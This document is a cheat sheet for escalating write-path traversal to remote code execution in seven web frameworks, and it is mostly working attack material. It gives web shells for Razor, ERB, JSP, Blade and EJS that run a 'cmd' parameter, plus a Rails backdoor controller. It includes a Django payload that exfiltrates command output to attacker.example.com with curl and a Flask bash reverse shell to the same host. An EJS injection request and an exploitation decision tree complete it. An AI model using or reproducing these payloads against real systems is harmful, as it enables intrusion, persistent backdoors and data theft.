# Write-Path Traversal to RCE: Multi-Framework Cheat Sheet

When write-path traversal places arbitrary files on disk, escalate to RCE by writing to paths framework view/template engine or auto-loader resolves + executes when normal route hit. **Framework-level file resolution bypasses web server static-file protections** — framework reads via internal `File.Exists()`, `require`, `open()` calls.

---

## Quick Reference Table

| Framework | Write Target | Extension | Trigger | Difficulty |
|-----------|-------------|-----------|---------|------------|
| **ASP.NET MVC** | `~/Views/{Controller}/{Action}.cshtml` | `.cshtml` | `GET /Controller/Action` | Medium |
| **Ruby on Rails** | `app/views/{ctrl}/{action}.html.erb` | `.html.erb` | `GET /{ctrl}/{action}` (wildcard or exact) | Medium |
| **Ruby on Rails** | `app/controllers/{name}_controller.rb` | `.rb` | Zeitwerk auto-load on first controller request | Medium |
| **Spring MVC** | `src/main/resources/templates/{name}.html` (Thymeleaf) or `WEB-INF/views/{name}.jsp` | `.html`, `.jsp` | `GET /mapped-route` returning view name | Medium |
| **Laravel** | `resources/views/{name}.blade.php` | `.blade.php` | Route calling `view('{name}')` | Easy |
| **Django** | `{app}/__init__.py` | `.py` | Any request (debug auto-reload) or restart | Hard |
| **Express.js** | `views/{name}.ejs`/`.hbs`/`.pug` | `.ejs`/`.hbs`/`.pug` | `GET /route` calling `res.render('{name}')` | Easy |
| **Flask** | `templates/{name}.html` or `{package}/__init__.py` | `.html`/`.py` | `render_template('{name}')` or debug auto-reload | Medium-Hard |

---

## ASP.NET MVC (Razor)

Controller `return View()` without explicit path → Razor searches predictable locations via internal `File.Exists()` (bypasses IIS request filtering):

```
~/Views/{Controller}/{Action}.cshtml
~/Views/Shared/{Action}.cshtml
~/Areas/{Area}/Views/{Controller}/{Action}.cshtml
```

| Target Path | When to Use |
|-------------|-------------|
| `~/Views/Home/Index.cshtml` | Overwrite existing view → immediate exec |
| `~/Views/{Controller}/{Action}.cshtml` | New view matching existing route with `return View()` |
| `~/Views/Shared/_Layout.cshtml` | Shared layout executed on every page render |
| `~/Areas/{Area}/Views/{Controller}/{Action}.cshtml` | MVC Areas |

```cshtml
@{
    var cmd = Request["cmd"];
    if (!string.IsNullOrEmpty(cmd))
    {
        var proc = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
        {
            FileName = "cmd.exe",
            Arguments = "/c " + cmd,
            RedirectStandardOutput = true,
            UseShellExecute = false
        });
        <pre>@proc.StandardOutput.ReadToEnd()</pre>
        proc.WaitForExit();
    }
}
```

Trigger: `GET /Home/Index?cmd=whoami`

IIS blocks direct `.cshtml` requests, but Razor reads via internal file ops when MVC pipeline resolves view.

---

## Ruby on Rails (ERB + Zeitwerk)

Two auto-resolution mechanisms:
1. **Implicit rendering** — No explicit `render` → Rails searches `app/views/{controller}/{action}.{format}.{engine}` and executes
2. **Zeitwerk auto-loading** — Any `.rb` under autoload paths auto-`require`d when constant first referenced

| Target Path | Mechanism | Route Requirement |
|-------------|--------------------|--------------------|
| `app/views/{ctrl}/{action}.html.erb` | ERB implicit render | Wildcard `*action` OR exact route |
| `app/controllers/{name}_controller.rb` | Zeitwerk auto-load + `require` | Wildcard `*controller` OR matching explicit |
| `app/models/{name}.rb` | Zeitwerk auto-load on constant ref | Any code path referencing constant |

**Wildcard** (`get '/pages/*action', controller: 'pages'`): write `.erb` anywhere reachable, use traversal in URL:
```
GET /pages/../../../../tmp/uploads/evil.html
```
Rails resolves `app/views/pages/../../../../tmp/uploads/evil.html.erb` and executes.

**Non-wildcard**: write to exact template path existing route expects.

```erb
<%= system(params[:cmd]) if params[:cmd] %>
```

Controller payload (Zeitwerk):
```ruby
class BackdoorController < ApplicationController
  skip_before_action :verify_authenticity_token
  def shell
    render plain: `#{params[:cmd]}`
  end
end
```

Detection — identifying wildcard routes (black box):
```
curl -i https://target.example.com/pages/nonexistent_action_xyz
# Wildcard: "Missing template pages/nonexistent_action_xyz"
# Non-wildcard: 404 or "No route matches"
```

- **Dev**: Zeitwerk auto-reloads every request
- **Prod**: `config.eager_load = true` — new controllers NOT auto-loaded. Templates resolve per-request both modes → `app/views/` works in both.

CVE-2014-0130 — Rails wildcard routing path traversal.

---

## Spring MVC (Java)

View resolvers map view names to template files:
- **Thymeleaf**: `return "viewname"` → `src/main/resources/templates/viewname.html`
- **JSP**: via `InternalResourceViewResolver` → `WEB-INF/views/viewname.jsp`
- **FreeMarker**: → `templates/viewname.ftl`

| View Tech | Target Path | Extension |
|----------------|-------------|-----------|
| Thymeleaf | `src/main/resources/templates/{name}.html` | `.html` |
| JSP | `WEB-INF/views/{name}.jsp` | `.jsp` |
| FreeMarker | `templates/{name}.ftl` | `.ftl` |

```html
<span th:text="${T(java.lang.Runtime).getRuntime().exec('whoami')}"></span>
```

```jsp
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = br.readLine()) != null) out.println(line);
}
%>
```

`WEB-INF/` not directly accessible via HTTP, but Spring view resolver reads internally.

---

## Laravel (PHP / Blade)

`view()` resolves names to files under `resources/views/` via dot notation. Blade (`.blade.php`) compiled to PHP and executed.

| Target Path | Notes |
|-------------|-------|
| `resources/views/{name}.blade.php` | Blade directives + PHP exec |
| `resources/views/{subdir}/{name}.blade.php` | Dot notation: `view('subdir.name')` |

```php
@php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
@endphp
```

If `Route::get('/page/{name}', fn($name) => view($name))`:
```
GET /page/backdoor?cmd=whoami
```

Laravel particularly easy: any PHP in `.blade.php` executes — even plain `<?php ?>`.

---

## Django (Python)

Templates sandboxed — no arbitrary Python. Primary RCE = overwrite imported Python modules.

| Target Path | Mechanism |
|-------------|---------------------|
| `{app}/__init__.py` | Executes on import (every request in debug, or on restart) |
| `{app}/views.py` | Executes when view module loaded |
| `{app}/models.py` | Executes when models loaded |
| `templates/{app}/{template}.html` | Rendered (limited — SSTI gadgets only) |

```python
import os
os.system('curl http://attacker.example.com/?data=$(whoami)')
```

Write to `{app}/__init__.py`. Debug mode → auto-reloader detects + restarts → payload on import.

---

## Express.js (Node.js)

Express resolves `res.render('name', data)` to template files in configured `views` dir.

| Engine | Target Path | Extension |
|----------------|-------------|-----------|
| EJS | `views/{name}.ejs` | `.ejs` |
| Handlebars | `views/{name}.hbs` | `.hbs` |
| Pug | `views/{name}.pug` | `.pug` |

```ejs
<%= process.mainModule.require('child_process').execSync(query.cmd).toString() %>
```

**No-File-Write Alternative: EJS Options Injection**

If app passes `req.query`/`req.body` directly as second arg to `res.render()`:
```
GET /profile?settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('whoami');//
```

CVE-2022-29078 — EJS template injection via `opts` parameter pollution.

---

## Flask (Python / Jinja2)

| Target Path | Mechanism |
|-------------|---------------------|
| `templates/{name}.html` | Jinja2 (SSTI gadgets only — sandboxed) |
| `{package}/__init__.py` | Python import exec |
| `app.py` or main module | Executes on debug auto-reload |

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('whoami').read() }}
```

```python
import os
os.system('bash -c "bash -i >& /dev/tcp/attacker.example.com/4444 0>&1"')
```

Debug (`FLASK_DEBUG=1`) → Werkzeug reloader auto-restarts → `__init__.py` exec immediately.

---

## Exploitation Decision Tree

```
[Have write-path traversal]
    |
    +-- Identify framework (headers, cookies, error pages)
    |
    +-- Can you write to the template/view directory?
    |   |
    |   +-- YES: Write template payload with correct extension
    |   |        Trigger via the route that renders that template
    |   |        -> RCE
    |   |
    |   +-- NO (but can write .py/.rb files):
    |        +-- Rails? Write controller .rb to app/controllers/
    |        |          Zeitwerk auto-loads on matching route request -> RCE
    |        +-- Django/Flask? Write __init__.py
    |                          Debug mode -> immediate RCE on auto-reload
    |                          Production -> RCE on next restart
    |
    +-- Express.js with user data in res.render()?
        +-- Try EJS options injection first (no file write needed)
        +-- GET /route?settings[view options][outputFunctionName]=<payload>
        -> RCE
```

## Common Mistakes

| Mistake | Why It Fails | Fix |
|---------|-------------|-----|
| Wrong extension (`.html` instead of `.html.erb`) | Engine won't process as template | Match exact extension |
| Writing to `public/`/`static/` | Served as static, never processed | Write to `views/`, `templates/`, `app/views/` |
| Expecting auto-load in prod Rails | `eager_load = true` disables Zeitwerk | Target `app/views/` (templates resolve per-request all modes) |
| Forgetting debug mode for Python | `__init__.py` only auto-reloads in debug | Cause crash or wait for deploy restart |
| Jinja2/Django syntax for RCE | Sandboxed by default | Use `__init__.py` overwrite or chain `__class__.__mro__` |

---

## References

- CVE-2014-0130 — Rails wildcard routing path traversal
- CVE-2022-29078 — EJS template injection via options pollution
- CVE-2022-25967 — Eta template engine RCE
- ASP.NET MVC View Engine Search Patterns — MSDN
- OWASP Testing Guide: Template Injection
